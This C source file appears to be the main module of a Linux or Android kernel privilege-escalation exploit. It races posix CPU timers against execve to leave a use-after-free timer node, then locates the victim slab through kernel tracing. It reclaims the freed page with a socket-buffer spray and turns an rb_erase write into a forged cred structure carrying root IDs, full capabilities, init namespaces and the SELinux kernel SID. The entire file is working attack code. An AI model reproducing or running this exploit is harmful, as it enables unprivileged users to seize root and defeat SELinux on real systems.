#define _GNU_SOURCE
#include <stdio.h>
#include <stdarg.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <fcntl.h>
#include <poll.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdatomic.h>
#include <time.h>
#include <pthread.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/wait.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/stat.h>
#include <sys/utsname.h>

#include "posix_timer_internal.h"

static int prepare_fragmented_range(void)
{
    size_t len = (size_t)VMA_COUNT * PAGE;
    int fd = (int)syscall(SYS_memfd_create, "vma-page", 1);
    void *base;
    if (fd < 0 || ftruncate(fd, PAGE))
        return -1;
    base = mmap(NULL, len, PROT_NONE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (base == MAP_FAILED)
        return -1;
    for (unsigned long i = 0; i < VMA_COUNT; i++)
    {
        void *want = (char *)base + i * PAGE;
        if (mmap(want, PAGE, PROT_READ, MAP_SHARED | MAP_FIXED, fd, 0) != want)
            return -1;
    }
    close(fd);
    ptimer_state()->frag_base = base;
    ptimer_state()->frag_len = len;
    return 0;
}

static int locker_fn(void *x)
{
    int prot = PROT_NONE;
    unsigned slot = (unsigned)atomic_fetch_add(&ptimer_state()->locker_cpu, 1);
    (void)x;
    ptimer_pin(slot ? 3 : 1);
    while (!atomic_load(&ptimer_state()->go))
        sched_yield();
    atomic_fetch_add(&ptimer_state()->locker_started, 1);
    while (!atomic_load(&ptimer_state()->stop))
    {
        syscall(SYS_mprotect, ptimer_state()->frag_base, ptimer_state()->frag_len, prot);
        prot = prot == PROT_NONE ? PROT_READ : PROT_NONE;
    }
    _exit(0);
}
static int killer_fn(void *x)
{
    int tid, tgid;
    (void)x;
    ptimer_pin(2);
    while (!(tid = atomic_load(&ptimer_state()->exec_tid)))
        sched_yield();
    tgid = atomic_load(&ptimer_state()->target_tgid);
    for (;;)
    {
        long r = syscall(SYS_tgkill, tgid, tid, 0);
        if (r < 0 && errno == ESRCH)
            break;
        sched_yield();
    }
    syscall(SYS_tgkill, tgid, tgid, SIGKILL);
    atomic_store(&ptimer_state()->stop, 1);
    _exit(0);
}
static int spawn_vm_helper(int (*fn)(void *))
{
    void *st = mmap(NULL, HELPER_STACK, PROT_READ | PROT_WRITE,
                    MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (st == MAP_FAILED)
        return -1;
    int p = clone(fn, (char *)st + HELPER_STACK, CLONE_VM | SIGCHLD, NULL);
    if (p < 0)
        munmap(st, HELPER_STACK);
    return p;
}

static void *exec_thread(void *x)
{
    struct sigevent ev_none, ev_victim;
    struct itimerspec dormant;
    char b = 'R', ack;
    char *const argv[] = {(char *)"", NULL};
    char *const envp[] = {NULL};
    (void)x;
    ptimer_pin(2);
    prctl(PR_SET_NAME, "yexec", 0, 0, 0);
    memset(&ev_none, 0, sizeof(ev_none));
    ev_none.sigev_notify = SIGEV_NONE;
    memset(&ev_victim, 0, sizeof(ev_victim));
    ev_victim.sigev_notify = SIGEV_SIGNAL;
    ev_victim.sigev_signo = SIGRTMIN;
    memset(&dormant, 0, sizeof(dormant));
    dormant.it_value.tv_sec = 3600;

    if (write(ptimer_state()->ready_w, &b, 1) != 1)
        _exit(117);
    if (read(ptimer_state()->ack_r, &ack, 1) != 1)
        _exit(118);

    for (int i = 0; i < NTIMERS; i++)
    {
        timer_t t;
        struct sigevent *e = (i == VICTIM_IDX) ? &ev_victim : &ev_none;
        if (timer_create(CLOCK_THREAD_CPUTIME_ID, e, &t))
            _exit(120);
        if (i == VICTIM_IDX && timer_settime(t, 0, &dormant, NULL))
            _exit(121);
    }
    {
        int tid = (int)syscall(SYS_gettid);
        atomic_store(&ptimer_state()->exec_tid, tid);
        if (write(ptimer_state()->tid_w, &tid, sizeof(tid)) != sizeof(tid))
            _exit(122);
    }
    /* Keep the target paused until the parent has captured V and armed the
     * spray; the free still has not happened at this point. */
    if (ptimer_state()->timer_go_r >= 0)
    {
        char tgo;

        if (read(ptimer_state()->timer_go_r, &tgo, 1) != 1)
            _exit(124);
    }
    atomic_store(&ptimer_state()->go, 1);
    while (atomic_load(&ptimer_state()->locker_started) < LOCKERS)
        sched_yield();
    for (volatile unsigned long i = 0; i < 5000000UL; i++)
        __asm__ volatile("" ::: "memory");
    execve("/proc/self/exe", argv, envp);
    _exit(123);
}

static void run_target(void)
{
    pthread_t th;
    sigset_t set;
    atomic_store(&ptimer_state()->target_tgid, (int)getpid());
    ptimer_pin(2);
    if (prepare_fragmented_range())
        _exit(110);
    for (int i = 0; i < LOCKERS; i++)
        if (spawn_vm_helper(locker_fn) < 0)
            _exit(111);
    if (spawn_vm_helper(killer_fn) < 0)
        _exit(112);
    sigemptyset(&set);
    sigaddset(&set, SIGRTMIN);
    pthread_sigmask(SIG_BLOCK, &set, NULL);
    if (pthread_create(&th, NULL, exec_thread, NULL))
        _exit(114);
    for (;;)
        sched_yield();
}

static int wait_zombie(pid_t pid, siginfo_t *si)
{
    struct timespec pause = {.tv_nsec = 200000};
    for (int i = 0; i < 2000; i++)
    {
        memset(si, 0, sizeof(*si));
        if (waitid(P_PID, (id_t)pid, si, WEXITED | WNOHANG | WNOWAIT))
            return -1;
        if (si->si_pid == pid)
            return 0;
        nanosleep(&pause, NULL);
    }
    return -1;
}

static long now_ms(void)
{
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (long)ts.tv_sec * 1000 + ts.tv_nsec / 1000000;
}

/*
 * Stale timer node layout inside the reclaimed order-1 page.
 *   zero: parent=0 -> rb_erase writes 0 to target.
 *   fake: parent=node -> rb_erase writes node to target (task->cred); the
 *         fake cred fields are overlaid at the same offset by run_plant.
 */
static void build_payload(unsigned char *buf, size_t off,
                          unsigned long long parent, unsigned long long target)
{
    memset(buf, 0, SOCKBUF);
    *(unsigned long long *)(buf + off + 0x00) = parent;
    *(unsigned long long *)(buf + off + 0x10) = target;
}

static int read_panic_on_warn(void)
{
    FILE *f = fopen("/proc/sys/kernel/panic_on_warn", "r");
    int value = -1;

    if (f)
    {
        if (fscanf(f, "%d", &value) != 1)
            value = -1;
        fclose(f);
    }
    ptimer_logf("[ksu] panic_on_warn=%d\n", value);
    return value;
}

struct plant_res
{
    unsigned long long A;
    int ok;
    int retry;
};

static void run_plant(unsigned long long target, int tag, int mode,
                      struct plant_res *res, unsigned char *raw);

static int stage_write(unsigned long long target, int mode,
                       const char *what, unsigned char *raw,
                       struct plant_res *out)
{
    struct plant_res r;

    for (int attempt = 1; attempt <= 6; attempt++)
    {
        memset(&r, 0, sizeof(r));
        ptimer_logf("[+] stage %s target=%#llx mode=%s attempt=%d\n", what, target,
             mode == 2 ? "fake" : "zero", attempt);
        run_plant(target, 1, mode, &r, raw);
        if (r.ok)
        {
            if (out)
                *out = r;
            return 0;
        }
        if (!r.retry)
        {
            ptimer_logf("[-] stage %s failed\n", what);
            return -1;
        }
    }
    ptimer_logf("[-] stage %s exhausted retries\n", what);
    return -1;
}

struct spray_arg
{
    unsigned char *payload;
    int sock_first, sock_count, cpu, idx;
};

static void *spray_thread(void *x)
{
    struct spray_arg *a = x;
    int w = 0;

    atomic_store(&ptimer_state()->spray_tids[a->idx], (int)syscall(SYS_gettid));
    ptimer_pin(a->cpu);
    while (!atomic_load(&ptimer_state()->burst))
        sched_yield();
    /*
     * Spray continuously across the exec/free window.  The victim page is
     * freed during execve (before the zombie is reaped), so one uninterrupted
     * burst is more reliable than a two-phase split that can pause in the
     * middle of the window.  A small sleep keeps the parent's trace scan in
     * step with the spray so it stops soon after the victim page is taken,
     * leaving the buddy clean for the next plant.
     */
    while (!atomic_load(&ptimer_state()->stop_spray) && w < SPRAY_PRE + SPRAY_POST)
    {
        int k = a->sock_first + (w % a->sock_count);

        (void)write(ptimer_state()->pool[k][0], a->payload, SOCKBUF);
        w++;
        usleep(50);
    }
    return NULL;
}

static void run_plant(unsigned long long target, int tag, int mode,
                      struct plant_res *res, unsigned char *raw)
{
    unsigned long long ptrs[NTIMERS];
    unsigned long long pfn = 0, slab_pfn = 0;
    unsigned char *payload = NULL;
    pthread_t th[SPRAY_THREADS];
    struct spray_arg args[SPRAY_THREADS];
    int ready_p[2], ack_p[2], tid_p[2], timer_go[2];
    memset(res, 0, sizeof(*res));
    if (pipe(ready_p) || pipe(ack_p) || pipe(tid_p) || pipe(timer_go))
    {
        ptimer_logf("[-] plant%d pipe failed\n", tag);
        return;
    }
    pid_t T = fork();
    if (T < 0)
    {
        ptimer_logf("[-] plant%d fork failed\n", tag);
        return;
    }
    if (T == 0)
    {
        close(ready_p[0]);
        close(ack_p[1]);
        close(tid_p[0]);
        close(timer_go[1]);
        ptimer_state()->ready_w = ready_p[1];
        ptimer_state()->ack_r = ack_p[0];
        ptimer_state()->tid_w = tid_p[1];
        ptimer_state()->timer_go_r = timer_go[0];
        run_target();
        _exit(115);
    }
    close(ready_p[1]);
    close(ack_p[0]);
    close(tid_p[1]);
    close(timer_go[0]);
    ptimer_state()->timer_go_w = timer_go[1];
    char ch;
    if (read(ready_p[0], &ch, 1) != 1)
    {
        ptimer_logf("[-] plant%d trigger never ready\n", tag);
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        return;
    }
    ptimer_trace_start();
    if (write(ack_p[1], "A", 1) != 1)
        ptimer_logf("[-] ack failed\n");
    int etid = 0;
    if (read(tid_p[0], &etid, sizeof(etid)) != sizeof(etid))
        ptimer_logf("[-] exec tid not received\n");

    /*
     * The exec thread is paused after creating its 4096 timers.  Capture V,
     * the slab pfn and the linear-map base now, before the exec/free, so the
     * spray is already running when the victim slab returns to the buddy.
     */
    long n = ptimer_read_cpu(ptimer_state()->cpu, raw, 48u << 20);
    unsigned long long kept[NTIMERS];
    unsigned long long V = 0, site0 = 0;
    unsigned long long vslab;
    int nrec, nkeep = 0, slab_own = 0, free_seen = 0;

    nrec = n > 0 ? ptimer_scan_timer_allocs(raw, (size_t)n, etid, ptrs, NTIMERS,
                                     &site0)
                 : 0;
    if (!nrec || !site0)
    {
        ptimer_trace_stop();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        ptimer_logf("[-] plant%d victim not captured (recs=%d)\n", tag, nrec);
        return;
    }
    {
        int ns = 0, np = 0;
        unsigned long long base;

        base = ptimer_plant_base(raw, (size_t)n, etid, ptrs, nrec, &ns, &np);
        if (!base)
            base = ptimer_state()->base;
        if (!base || base < 0xffffff0000000000ULL ||
            base > 0xffffffc000000000ULL)
        {
            ptimer_trace_stop();
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            ptimer_logf("[-] plant%d bad base=%#llx ns=%d np=%d recs=%d\n",
                 tag, base, ns, np, nrec);
            return;
        }
        ptimer_state()->base = base;
        /*
         * The linear map is [base, 0xffffffc000000000) on this VA layout;
         * physical RAM is sparse and extends well past 16 GiB, so do not
         * bound by RAM size.  A pointer outside this window is a stale
         * kmem record or a mis-scanned site collision and must not shift
         * the victim index.
         */
        for (int i = 0; i < nrec; i++)
            if (ptrs[i] >= base && ptrs[i] < 0xffffffc000000000ULL)
                kept[nkeep++] = ptrs[i];
        ptimer_logf("[+] plant%d base=%#llx slabs=%d pfns=%d recs=%d kept=%d\n",
             tag, base, ns, np, nrec, nkeep);
    }
    if (nkeep <= VICTIM_IDX)
    {
        ptimer_trace_stop();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        ptimer_logf("[-] plant%d victim index missing (kept=%d)\n", tag, nkeep);
        return;
    }
    V = kept[VICTIM_IDX];
    vslab = V & ~0x1fffULL;
    for (int i = 0; i < nkeep; i++)
        if ((kept[i] & ~0x1fffULL) == vslab)
            slab_own++;
    pfn = (V - ptimer_state()->base) >> 12;
    slab_pfn = pfn & ~1ULL;
    ptimer_state()->slide = (site0 && ptimer_state()->site_static) ? (site0 - ptimer_state()->site_static) : ptimer_state()->cfg_slide;
    (void)site0;

    {
        size_t off = (size_t)((V & 0x1fff) + 0x78);

        payload = malloc(SOCKBUF);
        if (!payload)
        {
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            return;
        }
        if (mode == 2)
        {
            unsigned long long page = V & ~0x1fffULL;
            unsigned long long *c = (unsigned long long *)(payload + off);
            size_t blob = 0, cand[] = {0x1f00, 0x1000, 0x1800, 0x800,
                                       0x100, 0x0};
            int fit = 0;

            if (off + 0xb8 > 0x2000)
            {
                ptimer_logf("[-] plant%d fake cred spills off=%#zx; retryable\n",
                     tag, off);
                kill(T, SIGKILL);
                waitpid(T, NULL, 0);
                free(payload);
                payload = NULL;
                res->retry = 1;
                return;
            }
            for (size_t i = 0; i < sizeof(cand) / sizeof(cand[0]); i++)
            {
                size_t b = cand[i];

                if (b + 0x40 > 0x2000)
                    continue;
                if (b + 0x40 <= off || off + 0xb8 <= b)
                {
                    blob = b;
                    fit = 1;
                    break;
                }
            }
            if (!fit)
            {
                kill(T, SIGKILL);
                waitpid(T, NULL, 0);
                free(payload);
                payload = NULL;
                res->retry = 1;
                return;
            }
            build_payload(payload, off, V + 0x78, target);
            /* c[0]=A (usage), c[1]=uid/gid will be dirtied by rb erase,
             * c[2]=suid/sgid = target, both fixed by later zero plants. */
            c[3] = 0; /* euid/egid */
            c[4] = 0; /* fsuid/fsgid */
            c[5] = 0; /* securebits */
            for (int i = 6; i <= 10; i++)
                c[i] = ptimer_state()->fullcap; /* inh/prm/eff/bset/ambient */
            *(unsigned long long *)(payload + off + 0x80) =
                page + blob; /* security */
            *(unsigned long long *)(payload + off + 0x88) =
                ptimer_state()->image_base + ptimer_state()->root_user_off + ptimer_state()->slide;
            *(unsigned long long *)(payload + off + 0x90) =
                ptimer_state()->image_base + ptimer_state()->init_user_ns_off + ptimer_state()->slide;
            *(unsigned long long *)(payload + off + 0x98) =
                ptimer_state()->image_base + ptimer_state()->init_ucounts_off + ptimer_state()->slide;
            *(unsigned long long *)(payload + off + 0xa0) =
                ptimer_state()->image_base + ptimer_state()->init_groups_off + ptimer_state()->slide;
            *(unsigned int *)(payload + blob + SELINUX_BLOB_OFF) =
                SELINUX_SID_KERNEL;
            *(unsigned int *)(payload + blob + SELINUX_BLOB_OFF + 4) =
                SELINUX_SID_KERNEL;
            ptimer_logf("[+] plant%d fake cred off=%#zx blob=%#zx sec=%#llx\n",
                 tag, off, blob, page + blob);
        }
        else
        {
            build_payload(payload, off, 0, target);
        }
        ptimer_slab_usage("pre-exec");
        ptimer_logf("[+] plant%d V=%#llx A=%#llx pfn=%#llx slab=%#llx slide=%#llx "
             "recs=%d slab_own=%d/32 base=%#llx\n",
             tag, V, V + 0x78, pfn, slab_pfn, ptimer_state()->slide, nrec, slab_own,
             ptimer_state()->base);
    }

    atomic_store(&ptimer_state()->burst, 0);
    atomic_store(&ptimer_state()->burst2, 0);
    atomic_store(&ptimer_state()->stop_spray, 0);
    {
        int per = ptimer_state()->pool_n / SPRAY_THREADS;

        for (int i = 0; i < SPRAY_THREADS; i++)
        {
            args[i].payload = payload;
            args[i].sock_first = i * per;
            args[i].sock_count = per;
            args[i].cpu = i;
            args[i].idx = i;
            atomic_store(&ptimer_state()->spray_tids[i], -1);
            pthread_create(&th[i], NULL, spray_thread, &args[i]);
        }
    }
    /*
     * Start the spray before releasing the race: the victim page is freed
     * during execve, before the target reaps as a zombie, so waiting for the
     * zombie would miss the free window and lose the page to other callers.
     */
    atomic_store(&ptimer_state()->burst, 1);
    if (ptimer_state()->timer_go_w >= 0)
    {
        if (write(ptimer_state()->timer_go_w, "x", 1) != 1)
            ptimer_logf("[-] timer go failed\n");
        close(ptimer_state()->timer_go_w);
        ptimer_state()->timer_go_w = -1;
    }

    siginfo_t si;
    if (wait_zombie(T, &si))
    {
        atomic_store(&ptimer_state()->stop_spray, 1);
        atomic_store(&ptimer_state()->burst2, 1);
        for (int i = 0; i < SPRAY_THREADS; i++)
            pthread_join(th[i], NULL);
        ptimer_trace_stop();
        ptimer_logf("[-] plant%d no zombie; holding child\n", tag);
        ptimer_state()->held++;
        return;
    }
    ptimer_logf("[+] plant%d target=%d etid=%d zombie code=%d status=%d\n",
         tag, T, etid, si.si_code, si.si_status);
    if (si.si_code != CLD_KILLED)
    {
        atomic_store(&ptimer_state()->stop_spray, 1);
        atomic_store(&ptimer_state()->burst2, 1);
        for (int i = 0; i < SPRAY_THREADS; i++)
            pthread_join(th[i], NULL);
        ptimer_trace_stop();
        if (si.si_code == CLD_EXITED)
        {
            int st = 0;

            /* execve succeeded: no stale node, safe to reap and retry. */
            waitpid(T, &st, 0);
            ptimer_logf("[-] plant%d exec succeeded (status=%d); retryable\n",
                 tag, si.si_status);
            res->retry = 1;
            free(payload);
            return;
        }
        ptimer_logf("[-] plant%d reap status not SIGKILL; holding zombie\n", tag);
        ptimer_state()->held++;
        return;
    }
    /*
     * Phase 1 is already spraying.  When the victim page is freed, release
     * phase 2 immediately; detecting the free before the allocation would
     * otherwise leave the page to the next caller.
     */
    long t1 = now_ms();
    int hit = 0;

    while (!hit && now_ms() - t1 < 15000)
    {
        for (int cpu = 0; cpu < 8 && !hit; cpu++)
        {
            long m = ptimer_read_fd(ptimer_state()->rawfd[cpu], raw, 32u << 20);

            if (m <= 0)
                continue;
            if (ptimer_scan_page_alloc_ours(raw, (size_t)m, slab_pfn))
            {
                hit = 1;
            }
            else if (!free_seen &&
                     ptimer_scan_page_free(raw, (size_t)m, slab_pfn))
            {
                free_seen = 1;
                atomic_store(&ptimer_state()->burst2, 1);
            }
        }
        if (!hit)
            usleep(50);
    }
    atomic_store(&ptimer_state()->stop_spray, 1);
    atomic_store(&ptimer_state()->burst2, 1);
    for (int i = 0; i < SPRAY_THREADS; i++)
        pthread_join(th[i], NULL);
    ptimer_trace_stop();
    for (int cpu = 0; cpu < 8 && !hit; cpu++)
    {
        long m = ptimer_read_fd(ptimer_state()->rawfd[cpu], raw, 32u << 20);

        if (m > 0 && ptimer_scan_page_alloc_ours(raw, (size_t)m, slab_pfn))
            hit = 1;
    }
    ptimer_logf("[+] plant%d free_seen=%d burst hit=%d after %ldms\n",
         tag, free_seen, hit, now_ms() - t1);
    if (!hit)
    {
        ptimer_logf("[-] plant%d burst missed; holding zombie\n", tag);
        ptimer_state()->held++;
        return;
    }

    usleep(1000);
    int st = 0;
    waitpid(T, &st, 0);
    ptimer_logf("[+] plant%d reaped status=%#x\n", tag, st);
    res->A = V + 0x78;
    res->ok = 1;
    ptimer_logf("[+] plant%d write mode=%s target=%#llx\n", tag,
         mode == 2 ? "fake" : "zero", target);
    free(payload);
}

uint64_t ptimer_slide(void)
{
    return ptimer_state()->slide;
}

uint64_t ptimer_last_plant(void)
{
    return ptimer_state()->last_plant;
}

int ptimer_retain_pages(void)
{
    pid_t keeper = fork();

    if (keeper < 0)
        return -1;
    if (keeper == 0) {
        ptimer_pin(ptimer_state()->cpu);
        for (;;)
            pause();
    }
    ptimer_logf("[i] page keeper pid=%d holds the reclaimed pages\n", (int)keeper);
    return 0;
}

int ptimer_write(const struct ptimer_config *config, uint64_t target, int fake)
{
    struct plant_res result;

    ptimer_apply_config(config);
    memset(&result, 0, sizeof(result));
    ptimer_state()->last_plant = 0;
    if (stage_write((unsigned long long)target, fake ? 2 : 0, "", ptimer_state()->raw,
                    &result) != 0) {
        return -1;
    }
    if (result.ok) ptimer_state()->last_plant = result.A;
    return 0;
}
